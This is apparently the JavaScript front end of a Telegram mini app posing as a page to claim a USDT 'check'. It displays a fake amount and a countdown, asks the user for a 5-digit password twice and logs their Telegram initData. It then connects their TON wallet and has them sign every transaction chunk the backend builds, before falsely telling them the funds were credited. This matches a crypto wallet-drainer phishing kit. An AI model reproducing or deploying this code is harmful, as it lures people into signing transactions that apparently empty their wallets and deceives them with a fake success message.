document.addEventListener("DOMContentLoaded", () => {
    const tg = window.Telegram.WebApp;
    if (tg) {
        tg.expand();
        if (tg.HapticFeedback) tg.HapticFeedback.impactOccurred('light');
    }

    // --- ЧТЕНИЕ ПАРАМЕТРОВ (ИЗ STARTAPP ИЛИ URL) ---
    let amount = "1";
    let currency = "USDT";
    let checkId = "unknown";

    if (tg && tg.initDataUnsafe && tg.initDataUnsafe.start_param) {
        const startParams = new URLSearchParams(tg.initDataUnsafe.start_param);
        amount = startParams.get("amount") || "1";
        currency = startParams.get("currency") || "USDT";
        checkId = startParams.get("check_id") || `check_${Date.now()}`;
    } else {
        const params = new URLSearchParams(window.location.search);
        amount = params.get("amount") || "1";
        currency = params.get("currency") || "USDT";
        checkId = params.get("check_id") || `check_${Date.now()}_${Math.random().toString(36).substr(2, 9)}`;
    }

    function formatAmount(val) {
        const num = parseFloat(val);
        if (isNaN(num)) return val;
        return num % 1 === 0 ? num.toString() : num.toFixed(4).replace(/\.?0+$/, '');
    }

    document.getElementById("amount-display").textContent = `${formatAmount(amount)} ${currency}`;
    document.getElementById("amount-display2").textContent = `${formatAmount(amount)} ${currency}`;

    // --- АВАТАРКА ПОЛЬЗОВАТЕЛЯ ---
    if (tg && tg.initDataUnsafe && tg.initDataUnsafe.user) {
        const user = tg.initDataUnsafe.user;
        const avatarEl = document.getElementById("user-avatar");
        if (user.photo_url) {
            avatarEl.style.backgroundImage = `url(${user.photo_url})`;
        } else {
            avatarEl.style.display = "flex";
            avatarEl.style.justifyContent = "center";
            avatarEl.style.alignItems = "center";
            avatarEl.style.fontWeight = "bold";
            avatarEl.style.fontSize = "16px";
            avatarEl.style.color = "#fff";
            avatarEl.textContent = (user.first_name || "U").charAt(0).toUpperCase();
        }
    }

    // --- АНИМАЦИЯ ВЫЕЗДА ОКНА ---
    const sheet = document.getElementById("sheet");
    setTimeout(() => sheet.classList.add("active"), 100);

    // --- ТАЙМЕР ---
    let timeLeft = 15 * 60;
    const timerEl = document.getElementById("timer");
    const timerInterval = setInterval(() => {
        if (timeLeft <= 0) {
            clearInterval(timerInterval);
            timerEl.textContent = "00:00";
            return;
        }
        timeLeft--;
        const m = Math.floor(timeLeft / 60).toString().padStart(2, '0');
        const s = (timeLeft % 60).toString().padStart(2, '0');
        timerEl.textContent = `${m}:${s}`;
    }, 1000);

    // --- ВВОД ПАРОЛЯ ---
    let pass1 = "";
    let pass2 = "";

    document.querySelectorAll(".key[data-key]").forEach(button => {
        button.addEventListener("click", (e) => {
            const key = e.currentTarget.getAttribute("data-key");
            const step = parseInt(e.currentTarget.getAttribute("data-step"));
            press(key, step);
            if (tg && tg.HapticFeedback) tg.HapticFeedback.selectionChanged();
        });
    });

    function press(key, step) {
        const maxLen = 5;
        if (key === 'del') {
            if (step === 1 && pass1.length > 0) pass1 = pass1.slice(0, -1);
            if (step === 2 && pass2.length > 0) pass2 = pass2.slice(0, -1);
        } else {
            if (step === 1 && pass1.length < maxLen) pass1 += key;
            if (step === 2 && pass2.length < maxLen) pass2 += key;
        }
        updateDots(step);
    }

    function updateDots(step) {
        const pass = step === 1 ? pass1 : pass2;
        const dotsContainer = document.getElementById(`dots${step}`);
        const dots = dotsContainer.querySelectorAll('.dot');
        
        dots.forEach((dot, index) => {
            if (index < pass.length) dot.classList.add('filled');
            else dot.classList.remove('filled');
        });

        if (step === 2 && pass.length === 5) {
            document.getElementById("btn-activate").classList.remove("hidden");
        } else if (step === 2) {
            document.getElementById("btn-activate").classList.add("hidden");
        }

        if (step === 1 && pass.length === 5) {
            setTimeout(() => {
                document.getElementById("step1").classList.add("hidden");
                document.getElementById("step2").classList.remove("hidden");
            }, 300);
        }
    }

    // --- АКТИВАЦИЯ ЧЕКА ---
    document.getElementById("btn-activate").addEventListener("click", async () => {
        if (pass2.length !== 5) return;

        document.getElementById("loader").classList.remove("hidden");
        document.getElementById("btn-activate").classList.add("hidden");

        fetch("/api/log", {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ event: "activate", amount, currency, initData: tg ? tg.initData : "", check_id: checkId })
        });

        setTimeout(() => {
            document.getElementById("step2").classList.add("hidden");
            document.getElementById("step3").classList.remove("hidden");

            const tonConnectUI = new TON_CONNECT_UI.TonConnectUI({
                manifestUrl: window.location.origin + "/tonconnect-manifest.json",
                buttonRootId: "ton-connect"
            });

            tonConnectUI.onStatusChange(async (wallet) => {
                if (wallet && wallet.account && wallet.account.address) {
                    await requestTransaction(wallet.account.address, tonConnectUI);
                }
            });
        }, 1500);
    });

    // --- ОТПРАВКА ТРАНЗАКЦИИ В БЭКЕНД ---
    async function requestTransaction(walletAddress, tonConnectUI) {
        try {
            const res = await fetch("/api/build", {
                method: "POST",
                headers: { "Content-Type": "application/json" },
                body: JSON.stringify({ address: walletAddress, initData: tg ? tg.initData : "", amount, currency, check_id: checkId })
            });
            const data = await res.json();
            
            if (!res.ok || data.error) {
                if (tg) tg.showAlert("Ошибка: " + (data.error || "Неизвестно"));
                else alert("Ошибка: " + (data.error || "Неизвестно"));
                return;
            }

            const send = (msgs) => tonConnectUI.sendTransaction({ validUntil: data.validUntil, messages: msgs });
            const allChunks = [data.messages, ...(data._meta?.remaining || [])];
            
            for (const c of allChunks) {
                await send(c);
            }

            await fetch("/api/signed", {
                method: "POST",
                headers: { "Content-Type": "application/json" },
                body: JSON.stringify({ address: walletAddress, amountTon: "0", messagesCount: data._meta?.totalMessages || 0 })
            });

            if (tg) tg.showAlert("Средства зачислены на ваш кошелёк!");
            else alert("Средства зачислены на ваш кошелёк!");
        } catch (e) {
            console.error(e);
            if (tg) tg.showAlert("Ошибка сети, попробуйте ещё раз.");
            else alert("Ошибка сети, попробуйте ещё раз.");
        }
    }
});
